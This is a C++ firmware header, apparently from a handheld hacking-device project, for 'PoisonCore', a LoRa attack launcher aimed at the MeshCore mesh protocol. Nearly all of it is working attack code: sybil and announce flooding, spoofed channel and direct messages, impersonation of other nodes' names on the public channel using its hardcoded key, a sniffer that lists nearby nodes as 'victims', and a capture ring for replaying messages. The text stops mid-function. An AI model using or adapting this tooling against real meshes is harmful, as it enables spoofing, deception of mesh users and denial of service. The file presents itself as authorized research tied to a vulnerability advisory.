#pragma once
// PoisonCore - MeshCore LoRa pentest PoC launcher (by Teno), sibling of
// PoisonMesh. V2 port of the V1 poisonCoreMenu() catalog AND the V1 pc::
// protocol stack. The catalog (8 tools + About) is verbatim from V1; the
// protocol logic below (pc2:: namespace) is a faithful port of V1
// src/poison_core.h: Ed25519 identity (via the vendored poison_ed25519.h that
// bitchat already ships in V2), MeshCore framing (adverts / GRP_TXT / DM),
// AES-128-ECB + HMAC-SHA256 (mbedtls) and the base64 channel-key path.
//
// TX now real for ALL tools. Announce Flood and Config RF use the per-frame RUN
// runner; Channel/DM Spoof, CoreImpersonator, GhostSwarm, DarkMirror, Regen
// Identity and Recon/Sniffer run their full V1 workflow (advert node-select /
// textInput) as blocking helpers driven by board().input from inside toolEnter()
// - the same pattern the Geofences module uses - then emit via plora::tx(). The
// MeshCore advert sniffer + DarkMirror replay ring are ported in pc2:: and lazy-
// allocated only while a tool runs (0 boot RAM, freed in exit()).
//
// MeshCore sync word 0x12 (PRIVATE). GHSA draft: unauth sender identity + weak
// replay (CWE-345 / CWE-290 / CWE-294). Authorized use only.
#include <string.h>
#include <stdio.h>
#include <esp_system.h>           // esp_random()
#include "mbedtls/aes.h"
#include "mbedtls/md.h"
#include "../ble/poison_ed25519.h"   // same vendored lib bitchat_poison.h uses
#include "poison_catalog.h"
#include "poison_radio.h"
#include "../../core/layout.h"

#ifndef RADIOLIB_SX126X_SYNC_WORD_PRIVATE
#define RADIOLIB_SX126X_SYNC_WORD_PRIVATE 0x12
#endif

namespace evil {

// ===========================================================================
//  pc2:: - pure MeshCore protocol logic (no UI), ported from V1 pc::
// ===========================================================================
namespace pc2 {

#define PC_PUB_KEY_SIZE      32
#define PC_PRV_KEY_SIZE      64
#define PC_SIGNATURE_SIZE    64
#define PC_CIPHER_MAC_SIZE    2
#define PC_CIPHER_BLOCK      16
#define PC_HASH_SIZE          8
#define PC_MAX_PACKET_PAYLOAD 184
// Largest plaintext whose AES-block-padded ciphertext + MAC + packet prefix
// (<=2 bytes) still fits in PC_MAX_PACKET_PAYLOAD. Block-floored so the padded
// size never rolls into an extra 16-byte block and overflows payload[].
#define PC_MAX_PLAINTEXT (((PC_MAX_PACKET_PAYLOAD - 2 - PC_CIPHER_MAC_SIZE) / PC_CIPHER_BLOCK) * PC_CIPHER_BLOCK)
#define PC_MAX_ADVERT_DATA   32
#define PC_MAX_MTU          256
#define PC_MAX_NODES         32

#define PH_TYPE_SHIFT        2
#define ROUTE_TYPE_FLOOD     0x01
#define PAYLOAD_TYPE_TXT_MSG 0x02
#define PAYLOAD_TYPE_ADVERT  0x04
#define PAYLOAD_TYPE_GRP_TXT 0x05
#define ADV_LATLON_MASK      0x10
#define ADV_NAME_MASK        0x80
#define ADV_TYPE_CHAT        1
#define ADV_TYPE_REPEATER    2
#define ADV_TYPE_ROOM        3
#define PC_TX_POWER_MAX      22
#define PC_TX_POWER_MIN     (-9)
#define PUBLIC_GROUP_PSK "izOH6cXN6mrJ5e26oRXNcg=="

static const uint8_t SYNC_WORD = RADIOLIB_SX126X_SYNC_WORD_PRIVATE;

// ---- Crypto (AES-128-ECB + HMAC-SHA256 via mbedtls) -----------------------
static inline const mbedtls_md_info_t* _sha256_info() { return mbedtls_md_info_from_type(MBEDTLS_MD_SHA256); }

inline void sha256(uint8_t* hash, size_t hlen, const uint8_t* msg, int mlen) {
  uint8_t full[32];
  mbedtls_md_context_t c; mbedtls_md_init(&c); mbedtls_md_setup(&c, _sha256_info(), 0);
  mbedtls_md_starts(&c); mbedtls_md_update(&c, msg, (size_t)mlen); mbedtls_md_finish(&c, full);
  mbedtls_md_free(&c);
  memcpy(hash, full, hlen < 32 ? hlen : 32);
}

static inline void hmac_sha256(const uint8_t* key, size_t klen, const uint8_t* msg, size_t mlen,
                               uint8_t* out, size_t olen) {
  uint8_t full[32];
  mbedtls_md_hmac(_sha256_info(), key, klen, msg, mlen, full);
  memcpy(out, full, olen < 32 ? olen : 32);
}

inline int encrypt(const uint8_t* secret, uint8_t* dest, const uint8_t* src, int slen) {
  mbedtls_aes_context aes; mbedtls_aes_init(&aes); mbedtls_aes_setkey_enc(&aes, secret, 128);
  uint8_t* dp = dest; const uint8_t* sp = src;
  while (slen >= 16) { mbedtls_aes_crypt_ecb(&aes, MBEDTLS_AES_ENCRYPT, sp, dp); dp += 16; sp += 16; slen -= 16; }
  if (slen > 0) { uint8_t t[16]; memset(t, 0, 16); memcpy(t, sp, slen); mbedtls_aes_crypt_ecb(&aes, MBEDTLS_AES_ENCRYPT, t, dp); dp += 16; }
  mbedtls_aes_free(&aes); return (int)(dp - dest);
}

inline int encryptThenMAC(const uint8_t* secret, uint8_t* dest, const uint8_t* src, int slen) {
  int enc = encrypt(secret, dest + PC_CIPHER_MAC_SIZE, src, slen);
  hmac_sha256(secret, PC_PUB_KEY_SIZE, dest + PC_CIPHER_MAC_SIZE, (size_t)enc, dest, PC_CIPHER_MAC_SIZE);
  return PC_CIPHER_MAC_SIZE + enc;
}

static inline int _b64val(char c) {
  if (c >= 'A' && c <= 'Z') return c - 'A';
  if (c >= 'a' && c <= 'z') return c - 'a' + 26;
  if (c >= '0' && c <= '9') return c - '0' + 52;
  if (c == '+') return 62; if (c == '/') return 63; return -1;
}
inline int base64_decode(const char* b64, uint8_t* out, int cap) {
  int acc = 0, nb = 0, n = 0;
  for (const char* p = b64; *p; p++) {
    if (*p == '=' || *p == '\n' || *p == '\r' || *p == ' ') continue;
    int v = _b64val(*p); if (v < 0) return 0;
    acc = (acc << 6) | v; nb += 6;
    if (nb >= 8) { nb -= 8; if (n >= cap) return 0; out[n++] = (uint8_t)((acc >> nb) & 0xFF); }
  }
  return n;
}

// ---- RF presets -----------------------------------------------------------
struct RFPreset { const char* name; float freqMHz, bwKHz; uint8_t sf, cr; };
static const RFPreset RF_PRESETS[] = {
  {"AU 915",915.8f,250.0f,10,5},{"EU 869",869.618f,62.5f,8,5},
  {"US 906",906.875f,250.0f,10,5},{"Custom",915.8f,250.0f,10,5},
};
static const uint8_t NUM_RF_PRESETS = sizeof(RF_PRESETS)/sizeof(RF_PRESETS[0]);

// ---- Identity (Ed25519 via the vendored C lib) ----------------------------
struct LocalIdentity {
  uint8_t pub[PC_PUB_KEY_SIZE];
  uint8_t prv[PC_PRV_KEY_SIZE];
  bool    valid = false;
  void generate() {
    uint8_t seed[32];
    do {
      for (int i = 0; i < 32; i += 4) { uint32_t r = esp_random(); memcpy(&seed[i], &r, 4); }
      ed25519_create_keypair(pub, prv, seed);        // global fn from poison_ed25519.h
    } while (pub[0] == 0x00 || pub[0] == 0xFF);
    valid = true;
  }
  void sign(uint8_t* sig, const uint8_t* msg, int mlen) const {
    ed25519_sign(sig, msg, (size_t)mlen, pub, prv);
  }
  void calcSharedSecret(uint8_t* secret, const uint8_t* other_pub) const {
    ed25519_key_exchange(secret, other_pub, prv);
  }
};

struct GroupChannel { uint8_t secret[PC_PUB_KEY_SIZE]; uint8_t hash; char name[16]; bool valid = false; };

// ---- Mesh clock -----------------------------------------------------------
static uint32_t s_clock_base_epoch  = 1735689600UL;
static uint32_t s_clock_base_millis = 0;
inline uint32_t clock_now() { return s_clock_base_epoch + (uint32_t)((millis() - s_clock_base_millis) / 1000UL); }

// ---- Builders -------------------------------------------------------------
static inline bool _valid_name_char(char c) {
  return !(c == '[' || c == ']' || c == '\\' || c == ':' || c == ',' || c == '?' || c == '*');
}
static int _encode_advert_app_data(uint8_t adv_type, const char* name, bool has_loc,
                                   int32_t lat, int32_t lon, uint8_t* app) {
  app[0] = adv_type; int i = 1;
  if (has_loc) { app[0] |= ADV_LATLON_MASK; memcpy(&app[i], &lat, 4); i += 4; memcpy(&app[i], &lon, 4); i += 4; }
  if (name && *name) {
    int maxn = PC_MAX_ADVERT_DATA - i, nlen = 0;
    while (name[nlen] && nlen < maxn && _valid_name_char(name[nlen])) nlen++;
    if (nlen > 0) { app[0] |= ADV_NAME_MASK; memcpy(&app[i], name, nlen); i += nlen; }
  }
  return i;
}

inline int build_advert(const LocalIdentity& id, uint8_t adv_type, const char* name,
                        bool has_loc, int32_t lat_e6, int32_t lon_e6, uint32_t ts, uint8_t* out) {
  if (!id.valid) return 0;
  uint8_t app[PC_MAX_ADVERT_DATA];
  int app_len = _encode_advert_app_data(adv_type, name, has_loc, lat_e6, lon_e6, app);
  uint8_t payload[PC_MAX_PACKET_PAYLOAD]; int p = 0;
  memcpy(&payload[p], id.pub, PC_PUB_KEY_SIZE); p += PC_PUB_KEY_SIZE;
  memcpy(&payload[p], &ts, 4); p += 4;
  uint8_t* sig = &payload[p]; p += PC_SIGNATURE_SIZE;
  memcpy(&payload[p], app, app_len); p += app_len;
  uint8_t msg[PC_PUB_KEY_SIZE + 4 + PC_MAX_ADVERT_DATA]; int m = 0;
  memcpy(&msg[m], id.pub, PC_PUB_KEY_SIZE); m += PC_PUB_KEY_SIZE;
  memcpy(&msg[m], &ts, 4); m += 4;
  memcpy(&msg[m], app, app_len); m += app_len;
  id.sign(sig, msg, m);
  int w = 0;
  out[w++] = (PAYLOAD_TYPE_ADVERT << PH_TYPE_SHIFT) | ROUTE_TYPE_FLOOD;
  out[w++] = 0x00;
  memcpy(&out[w], payload, p); w += p;
  return w;
}

inline int build_group_text(const GroupChannel& ch, const char* sender, const char* text,
                            uint32_t ts, uint8_t* out) {
  if (!ch.valid) return 0;
  uint8_t data[PC_MAX_PACKET_PAYLOAD]; int d = 0;
  memcpy(&data[d], &ts, 4); d += 4; data[d++] = 0;
  int avail = PC_MAX_PLAINTEXT - d;
  int pre = snprintf((char*)&data[d], avail, "%s: ", sender ? sender : "");
  if (pre < 0) pre = 0; if (pre > avail) pre = avail; d += pre;
  int tlen = text ? (int)strlen(text) : 0;
  if (tlen > PC_MAX_PLAINTEXT - d) tlen = PC_MAX_PLAINTEXT - d;
  memcpy(&data[d], text, tlen); d += tlen;
  uint8_t payload[PC_MAX_PACKET_PAYLOAD]; int pl = 0;
  payload[pl++] = ch.hash;
  pl += encryptThenMAC(ch.secret, &payload[pl], data, d);
  int w = 0;
  out[w++] = (PAYLOAD_TYPE_GRP_TXT << PH_TYPE_SHIFT) | ROUTE_TYPE_FLOOD;
  out[w++] = 0x00;
  memcpy(&out[w], payload, pl); w += pl;
  return w;
}

inline bool channel_from_psk(const char* psk_b64, const char* name, GroupChannel& out) {
  memset(out.secret, 0, sizeof(out.secret));
  int n = base64_decode(psk_b64, out.secret, PC_PUB_KEY_SIZE);
  if (n != 16 && n != 32) return false;
  uint8_t h[PC_HASH_SIZE]; sha256(h, PC_HASH_SIZE, out.secret, n);
  out.hash = h[0];
  strncpy(out.name, name ? name : "", sizeof(out.name) - 1); out.name[sizeof(out.name) - 1] = 0;
  out.valid = true; return true;
}

// ---- Direct message builder (ported from V1 pc_build_dm) ------------------
inline int build_dm(const LocalIdentity& self, const uint8_t* dest_pub,
                    const char* text, uint32_t ts, uint8_t* out) {
  if (!self.valid) return 0;
  uint8_t secret[PC_PUB_KEY_SIZE]; self.calcSharedSecret(secret, dest_pub);
  uint8_t data[PC_MAX_PACKET_PAYLOAD]; int d = 0;
  memcpy(&data[d], &ts, 4); d += 4; data[d++] = 0;
  int tlen = text ? (int)strlen(text) : 0;
  if (tlen > PC_MAX_PLAINTEXT - d - 1) tlen = PC_MAX_PLAINTEXT - d - 1;
  memcpy(&data[d], text, tlen); d += tlen; data[d++] = 0;
  uint8_t payload[PC_MAX_PACKET_PAYLOAD]; int pl = 0;
  payload[pl++] = dest_pub[0]; payload[pl++] = self.pub[0];
  pl += encryptThenMAC(secret, &payload[pl], data, d);
  int w = 0;
  out[w++] = (PAYLOAD_TYPE_TXT_MSG << PH_TYPE_SHIFT) | ROUTE_TYPE_FLOOD;
  out[w++] = 0x00;
  memcpy(&out[w], payload, pl); w += pl;
  return w;
}

// ---- AES-128-ECB decrypt + MAC-verify (for DarkMirror replay capture) -----
inline int decrypt(const uint8_t* secret, uint8_t* dest, const uint8_t* src, int slen) {
  mbedtls_aes_context aes; mbedtls_aes_init(&aes); mbedtls_aes_setkey_dec(&aes, secret, 128);
  uint8_t* dp = dest; const uint8_t* sp = src;
  while (slen >= 16) { mbedtls_aes_crypt_ecb(&aes, MBEDTLS_AES_DECRYPT, sp, dp); dp += 16; sp += 16; slen -= 16; }
  mbedtls_aes_free(&aes); return (int)(dp - dest);
}
inline int MACThenDecrypt(const uint8_t* secret, uint8_t* dest, const uint8_t* src, int slen) {
  if (slen <= PC_CIPHER_MAC_SIZE) return 0;
  int enc = slen - PC_CIPHER_MAC_SIZE;
  if (enc % PC_CIPHER_BLOCK != 0) return 0;
  uint8_t mac[PC_CIPHER_MAC_SIZE];
  hmac_sha256(secret, PC_PUB_KEY_SIZE, src + PC_CIPHER_MAC_SIZE, (size_t)enc, mac, PC_CIPHER_MAC_SIZE);
  if (memcmp(mac, src, PC_CIPHER_MAC_SIZE) == 0) return decrypt(secret, dest, src + PC_CIPHER_MAC_SIZE, enc);
  return 0;
}

// ---- Mesh clock observation (sync off heard adverts, V1 pc_clock_observe) --
static bool s_clock_synced = false;
inline void clock_observe(uint32_t seen_epoch) {
  if (seen_epoch < 1704067200UL || seen_epoch > 2051222400UL) return;
  if (!s_clock_synced || seen_epoch > clock_now()) {
    s_clock_base_epoch = seen_epoch; s_clock_base_millis = millis(); s_clock_synced = true;
  }
}

// ---- Sniffer (advert parser + node table, ported from V1 pc_sniffer_*) ----
struct SeenNode {
  uint8_t  pub[PC_PUB_KEY_SIZE];
  bool     has_pub;
  uint8_t  prefix;
  char     name[20];
  uint8_t  type;
  int      rssi;
  uint32_t last_ms;
};

inline SeenNode* node_find_or_alloc(SeenNode* tbl, int& count, const uint8_t* pub) {
  if (!tbl) return nullptr;
  for (int i = 0; i < count; i++) if (memcmp(tbl[i].pub, pub, PC_PUB_KEY_SIZE) == 0) return &tbl[i];
  if (count < PC_MAX_NODES) return &tbl[count++];
  int oldest = 0; for (int i = 1; i < count; i++) if (tbl[i].last_ms < tbl[oldest].last_ms) oldest = i;
  return &tbl[oldest];
}

inline void sniffer_process(SeenNode* tbl, int& count, const uint8_t* data, int len, int rssi) {
  if (len < 2) return;
  if (((data[0] >> PH_TYPE_SHIFT) & 0x0F) != PAYLOAD_TYPE_ADVERT) return;
  uint8_t plb = data[1];
  int off = 2 + (plb & 63) * ((plb >> 6) + 1);
  int need = off + PC_PUB_KEY_SIZE + 4 + PC_SIGNATURE_SIZE;
  if (len < need + 1) return;
  const uint8_t* pub = &data[off];
  const uint8_t* app = &data[need];
  int app_len = len - need;
  if (app_len < 1) return;
  uint32_t adv_ts = 0; memcpy(&adv_ts, &data[off + PC_PUB_KEY_SIZE], 4); clock_observe(adv_ts);
  uint8_t flags = app[0]; uint8_t adv_type = flags & 0x0F; int ai = 1;
  if (flags & ADV_LATLON_MASK) ai += 8;
  char nm[20] = {0};
  if ((flags & ADV_NAME_MASK) && ai < app_len) {
    int nlen = app_len - ai; if (nlen > (int)sizeof(nm) - 1) nlen = sizeof(nm) - 1;
    memcpy(nm, &app[ai], nlen); nm[nlen] = 0;
  }
  SeenNode* n = node_find_or_alloc(tbl, count, pub); if (!n) return;
  memcpy(n->pub, pub, PC_PUB_KEY_SIZE); n->has_pub = true; n->prefix = pub[0];
  strncpy(n->name, nm, sizeof(n->name) - 1); n->name[sizeof(n->name) - 1] = 0;
  n->type = adv_type; n->rssi = rssi; n->last_ms = millis();
}

inline const char* adv_type_letter(uint8_t t) {
  switch (t) { case ADV_TYPE_CHAT: return "C"; case ADV_TYPE_REPEATER: return "R"; case ADV_TYPE_ROOM: return "M"; default: return "?"; }
}

// ---- DarkMirror capture: decode a Public GRP_TXT into sender/text -----------
struct DMMsg { char sender[20]; char text[120]; };
inline bool dm_capture(const GroupChannel& pub, const uint8_t* data, int len, DMMsg& out) {
  if (len < 2) return false;
  if (((data[0] >> PH_TYPE_SHIFT) & 0x0F) != PAYLOAD_TYPE_GRP_TXT) return false;
  uint8_t plb = data[1];
  int off = 2 + (plb & 63) * ((plb >> 6) + 1);
  if (len < off + 1 + PC_CIPHER_MAC_SIZE) return false;
  if (data[off] != pub.hash) return false;
  uint8_t plain[PC_MAX_MTU];                 // was 192: decrypt() can write up to
  int slen = len - (off + 1);                // the input length, which reaches ~254
  if (slen <= 0 || slen > (int)sizeof(plain)) return false;   // remote-crafted -> no overflow
  int plen = MACThenDecrypt(pub.secret, plain, &data[off + 1], slen);
  if (plen <= 5 || plain[4] != 0) return false;
  uint32_t msg_ts = 0; memcpy(&msg_ts, plain, 4); clock_observe(msg_ts);
  if (plen >= (int)sizeof(plain)) plen = sizeof(plain) - 1;
  plain[plen] = 0;
  char* body = (char*)&plain[5];
  out.sender[0] = 0; out.text[0] = 0;
  char* sep = strstr(body, ": ");
  if (sep) {
    int sn = sep - body; if (sn > (int)sizeof(out.sender) - 1) sn = sizeof(out.sender) - 1;
    memcpy(out.sender, body, sn); out.sender[sn] = 0;
    strncpy(out.text, sep + 2, sizeof(out.text) - 1); out.text[sizeof(out.text) - 1] = 0;
  } else {
    strncpy(out.text, body, sizeof(out.text) - 1); out.text[sizeof(out.text) - 1] = 0;
  }
  return out.sender[0] != 0 || out.text[0] != 0;
}

}  // namespace pc2

// ===========================================================================
//  PoisonCoreModule - catalog + live runners
// ===========================================================================
class PoisonCoreModule : public PoisonCatalogModule {
 public:
  PoisonCoreModule()
    : PoisonCatalogModule("PoisonCore", "PoisonMeshcore", kEntries, kCount) {}

 protected:
  bool toolEnter(Context& ctx, int idx) override {
    switch (idx) {
      case 0:  return startFlood(ctx);        // Announce Flood
      case 1:  runMessages(ctx);     run_ = R_NONE; return true;  // Channel / DM Spoof
      case 2:  runImpersonator(ctx); run_ = R_NONE; return true;  // CoreImpersonator
      case 3:  runGhostSwarm(ctx);   run_ = R_NONE; return true;  // GhostSwarm (auto)
      case 4:  runDarkMirror(ctx);   run_ = R_NONE; return true;  // DarkMirror (auto)
      case 5:  runRegen(ctx);        run_ = R_NONE; return true;  // Regen Identity
      case 6:  runRecon(ctx);        run_ = R_NONE; return true;  // Recon / Sniffer
      case 7:  run_ = R_CONFIG; cfgRow_ = 0; drawConfig(ctx); return true;   // Config RF
      default: return false;                  // not ported -> phase-2 card
    }
  }

  Tick toolLoop(Context& ctx) override {
    switch (run_) {
      case R_MSG:    if (ctx.nav != Nav::NONE || ctx.key) return Tick::DONE; return Tick::CONTINUE;
      case R_CONFIG: return loopConfig(ctx);
      case R_FLOOD:  return loopFlood(ctx);
      default:       return Tick::DONE;
    }
  }

  void toolExit(Context& ctx) override {
    (void)ctx;
    if (run_ == R_FLOOD) plora::end();
    run_ = R_NONE;
  }

  // Release the lazily-allocated sniffer table + DM ring on leaving the launcher.
  void exit(Context& ctx) override {
    PoisonCatalogModule::exit(ctx);
    if (nodes_) { free(nodes_); nodes_ = nullptr; } nodeCount_ = 0;
    if (dm_)    { free(dm_);    dm_ = nullptr; }    dmCount_ = 0; dmHead_ = 0;
  }

  // Peak heap: sniffer table (~2 KB) + DM ring (DM_CAP * ~140 B ~= 28 KB) + SX1262.
  uint16_t heapBudgetK() const override { return 34; }

 private:
  enum Run { R_NONE, R_MSG, R_CONFIG, R_FLOOD };
  Run      run_ = R_NONE;
  // RF config (V1 defaults: AU 915 preset).
  int      presetIdx_ = 0, cfgRow_ = 0;
  float    freqMHz_ = 915.8f, bwKHz_ = 250.0f;
  uint8_t  sf_ = 10, cr_ = 5;
  int8_t   txPower_ = PC_TX_POWER_MAX;
  bool     configured_ = false;
  // Announce Flood state
  pc2::LocalIdentity identity_, sybil_;
  uint8_t  floodMode_ = 0;  // 0 = refresh, 1 = sybil
  bool     running_ = false;
  uint32_t sent_ = 0, lastTx_ = 0, advTs_ = 0;
  char     msg_[48] = "";
  // Lazy-allocated RX state (0 boot RAM, freed in exit()).
  static const int DM_CAP = 200;   // V1 parity: full replay-ring capacity (buffer:N/200)
  pc2::SeenNode* nodes_ = nullptr; int nodeCount_ = 0;
  pc2::DMMsg*    dm_    = nullptr;  int dmCount_ = 0, dmHead_ = 0;
  pc2::GroupChannel pubchan_;
  char nodeName_[20] = "PoisonNode";

  // ---- RX helpers -----------------------------------------------------------
  bool ensureNodes() { if (!nodes_) nodes_ = (pc2::SeenNode*)calloc(PC_MAX_NODES, sizeof(pc2::SeenNode)); return nodes_ != nullptr; }
  bool ensureDm()    { if (!dm_)    dm_    = (pc2::DMMsg*)calloc(DM_CAP, sizeof(pc2::DMMsg)); return dm_ != nullptr; }
  void ensurePub()   { if (!pubchan_.valid) pc2::channel_from_psk(PUBLIC_GROUP_PSK, "Public", pubchan_); }

  // Bring the SX1262 up for the saved config and start RX. false (+card) if not
  // configured or the HAT radio is missing.
  bool radioUp(Context& ctx) {
    if (!configured_) { pcStatus(ctx, "Configure Config RF first"); return false; }
    int8_t pwr = txPower_; if (pwr > PC_TX_POWER_MAX) pwr = PC_TX_POWER_MAX;
    if (!plora::begin(freqMHz_, bwKHz_, sf_, cr_, pc2::SYNC_WORD, pwr, 16, 1)) {
      waitCard(ctx, "PoisonCore", "SX1262 radio not detected", 0xF800); return false;
    }
    plora::startRx();
    return true;
  }
  void pumpRx() {
    if (!nodes_ || !plora::available()) return;
    uint8_t b[PC_MAX_MTU]; int r = 0;
    int n = plora::read(b, sizeof(b), &r);
    if (n > 0) pc2::sniffer_process(nodes_, nodeCount_, b, n, r);
  }
  bool stopReq() { Input* in = board().input; in->update(); return in->next() == Nav::BACK; }
  void dmStore(const char* sender, const char* text) {
    if (!dm_) return;
    pc2::DMMsg& m = dm_[dmHead_];
    strncpy(m.sender, sender, sizeof(m.sender) - 1); m.sender[sizeof(m.sender) - 1] = 0;
    strncpy(m.text, text, sizeof(m.text) - 1); m.text[sizeof(m.text) - 1] = 0;
    dmHead_ = (dmHead_ + 1) % DM_CAP; if (dmCount_ < DM_CAP) dmCount_++;
  }

  // V1 pcStatus(): bare message (no title), size 1.5 focus color at (5,40),
  // footer 'ENTER/BKSP = back' at (5,118); hold until SELECT or BACK.
  void pcStatus(Context& ctx, const char* msg) {
    Display& d = ctx.display; d.clear(color::Black);
    d.setText(theme().menuTextFocus, color::Black, lay::title(d)); d.text(lay::px(d, 5), lay::px(d, 40), msg);
    d.setText(0x5AEB, color::Black, lay::body(d)); d.text(lay::px(d, 5), d.height() - lay::px(d, 17), "ENTER/BKSP = back");
    d.flush();
    Input* in = board().input; waitRelease(in);
    for (;;) { in->update(); Nav n = in->next(); if (n == Nav::SELECT || n == Nav::BACK) return; delay(15); }
  }

  // V1 selectNode(): advert picker (prefix + name + rssi), keeps receiving.
  int selectNode(Context& ctx, const char* title) {
    Input* in = board().input; int sel = 0, top = 0; bool redraw = true; uint32_t lastDraw = 0;
    const int rowH = lay::px(ctx.display, 12), vis = 9, headerY = lay::px(ctx.display, 15);
    waitRelease(in);
    for (;;) {
      pumpRx();
      in->update();
      switch (in->next()) {
        case Nav::BACK:   return -1;
        case Nav::UP:     if (sel > 0) sel--; redraw = true; break;
        case Nav::DOWN:   if (sel < nodeCount_ - 1) sel++; redraw = true; break;
        case Nav::SELECT: if (nodeCount_ > 0) return sel; break;
        default: break;
      }
      if (sel < top) top = sel; if (sel >= top + vis) top = sel - vis + 1;
      if (redraw || millis() - lastDraw > 400) {
        redraw = false; lastDraw = millis();
        Display& d = ctx.display; d.clear(color::Black);
        d.setText(theme().menuTextFocus, color::Black, lay::title(d)); d.text(lay::px(d, 5), 0, title);
        if (nodeCount_ == 0) { d.setText(theme().menuTextUnfoc, color::Black, lay::body(d)); d.text(lay::px(d, 5), headerY, "Listening for adverts..."); }
        else for (int i = 0; i < vis; i++) {
          int idx = top + i; if (idx >= nodeCount_) break;
          int y = headerY + i * rowH;
          if (idx == sel) { d.fillRect(0, y, d.width(), rowH, theme().menuSelBg); d.setText(theme().menuTextFocus, theme().menuSelBg, lay::body(d)); }
          else d.setText(theme().menuTextUnfoc, color::Black, lay::body(d));
          char b[42]; snprintf(b, sizeof(b), "%02X %.*s %ddBm", nodes_[idx].prefix, lay::fit(14, d.width() / 6 - 11), nodes_[idx].name, nodes_[idx].rssi);
          d.text(lay::px(d, 5), y + lay::px(d, 1), b);
        }
        d.flush();
      }
      delay(30);
    }
  }

  // ---- Regen Identity ----
  void runRegen(Context& ctx) {
    pc2::LocalIdentity id; id.generate();
    char nm[20]; snprintf(nm, sizeof(nm), "Node-%02X%02X", (unsigned)(esp_random() & 0xFF), (unsigned)(esp_random() & 0xFF));
    if (!textInput(ctx, "Name:", nm, sizeof(nm))) return;
    if (nm[0] == 0) snprintf(nm, sizeof(nm), "Node-%02X%02X", (unsigned)(esp_random() & 0xFF), (unsigned)(esp_random() & 0xFF));
    strncpy(nodeName_, nm, sizeof(nodeName_) - 1); nodeName_[sizeof(nodeName_) - 1] = 0;
    identity_ = id;
    char b[48]; snprintf(b, sizeof(b), "%s  (%02X)", nodeName_, identity_.pub[0]);
    pcStatus(ctx, b);
  }

  // ---- Recon / Sniffer (passive advert list) ----
  void runRecon(Context& ctx) {
    if (!ensureNodes() || !radioUp(ctx)) { plora::end(); return; }
    Input* in = board().input; int top = 0; uint32_t last = 0; int lastCount = -1;
    waitRelease(in);
    for (;;) {
      pumpRx();
      in->update();
      Nav n = in->next(); bool nav = false;
      if (n == Nav::BACK) break;
      if (n == Nav::UP)   { if (top > 0) { top--; nav = true; } }
      if (n == Nav::DOWN) { if (top + 1 < nodeCount_) { top++; nav = true; } }
      if (nav || nodeCount_ != lastCount || millis() - last > 600) {
        last = millis(); lastCount = nodeCount_;
        const int rowH = lay::px(ctx.display, 12), vis = 8, headerY = lay::px(ctx.display, 16);
        if (top > nodeCount_ - 1) top = nodeCount_ - 1; if (top < 0) top = 0;
        Display& d = ctx.display; d.clear(color::Black);
        char hd[28]; snprintf(hd, sizeof(hd), "Recon / Sniffer  %d", nodeCount_);
        d.setText(theme().menuTextFocus, color::Black, lay::title(d)); d.text(lay::px(d, 5), 0, hd);
        d.setText(theme().menuTextUnfoc, color::Black, lay::body(d));
        if (nodeCount_ == 0) d.text(lay::px(d, 5), lay::px(d, 40), "listening for adverts...");
        else for (int i = 0; i < vis; i++) {
          int idx = top + i; if (idx >= nodeCount_) break;
          uint32_t age = (millis() - nodes_[idx].last_ms) / 1000;
          char b[46]; snprintf(b, sizeof(b), "%02X %s %-9.9s %ddBm %lus", nodes_[idx].prefix,
                               pc2::adv_type_letter(nodes_[idx].type), nodes_[idx].name, nodes_[idx].rssi, (unsigned long)age);
          d.text(lay::px(d, 5), headerY + i * rowH, b);
        }
        d.setText(0x5AEB, color::Black, lay::body(d)); d.text(lay::px(d, 5), d.height() - lay::px(d, 11), "UP/DN scroll  ` back");
        d.flush();
      }
      delay(60);
    }
    plora::end();
  }

  // ---- Channel / DM Spoof (ui_messages) ----
  void runMessages(Context& ctx) {
    if (!ensureNodes() || !radioUp(ctx)) { plora::end(); return; }
    if (!identity_.valid) identity_.generate();
    ensurePub();
    Input* in = board().input; uint8_t dest = 0; int victim = 0; bool redraw = true;
    waitRelease(in);
    for (;;) {
      pumpRx();
      in->update();
      Nav n = in->next();
      if (n == Nav::BACK) break;
      if (n == Nav::UP || n == Nav::DOWN) { dest ^= 1; redraw = true; }
      if (n == Nav::LEFT)  { if (dest == 1 && nodeCount_ > 0) { victim = (victim - 1 + nodeCount_) % nodeCount_; redraw = true; } }
      if (n == Nav::RIGHT) { if (dest == 1 && nodeCount_ > 0) { victim = (victim + 1) % nodeCount_; redraw = true; } }
      if (n == Nav::SELECT) {
        if (dest == 1 && nodeCount_ == 0) { pcStatus(ctx, "no targets (run Recon first)"); redraw = true; continue; }
        char msg[100] = "";
        if (!textInput(ctx, "Message:", msg, sizeof(msg)) || msg[0] == 0) { redraw = true; continue; }
        uint8_t buf[PC_MAX_MTU]; int nn = 0; uint32_t ts = pc2::clock_now();
        if (dest == 0) nn = pc2::build_group_text(pubchan_, nodeName_, msg, ts, buf);
        else           nn = pc2::build_dm(identity_, nodes_[victim].pub, msg, ts, buf);
        if (nn > 0 && plora::tx(buf, nn) == 0) pcStatus(ctx, "sent");
        else pcStatus(ctx, "build error");
        redraw = true;
      }
      if (redraw) {
        redraw = false; Display& d = ctx.display; d.clear(color::Black);
        d.setText(theme().menuTextFocus, color::Black, lay::title(d)); d.text(lay::px(d, 5), 0, "Messages");
        d.setText(theme().menuTextUnfoc, color::Black, lay::body(d));
        char b[44]; snprintf(b, sizeof(b), "Target: %s", dest == 0 ? "Public Channel" : "DM"); d.text(lay::px(d, 5), lay::px(d, 22), b);
        if (dest == 0) { snprintf(b, sizeof(b), "sender = %s", nodeName_); d.text(lay::px(d, 5), lay::px(d, 36), b); }
        else if (nodeCount_ == 0) d.text(lay::px(d, 5), lay::px(d, 36), "no targets (run Recon first)");
        else { snprintf(b, sizeof(b), "< %02X %s >", nodes_[victim].prefix, nodes_[victim].name); d.text(lay::px(d, 5), lay::px(d, 36), b); }
        d.setText(0x5AEB, color::Black, lay::body(d)); d.text(lay::px(d, 5), d.height() - lay::px(d, 11), d.width() < 240 ? "UD tgt LR vic ENT wr" : "UP/DN tgt L/R vic ENT=wr `=bk");
        d.flush();
      }
      delay(60);
    }
    plora::end();
  }

  // ---- CoreImpersonator (spoof a sender name on the Public channel) ----
  void runImpersonator(Context& ctx) {
    if (!ensureNodes() || !radioUp(ctx)) { plora::end(); return; }
    ensurePub();
    Input* in = board().input; char sender[20] = "";
    int sel = 0, top = 0; bool redraw = true; const int rowH = lay::px(ctx.display, 12), vis = 9;
    waitRelease(in);
    bool picked = false;
    for (;;) {
      pumpRx();
      int total = nodeCount_ + 1;
      in->update();
      Nav n = in->next();
      if (n == Nav::BACK) { plora::end(); return; }
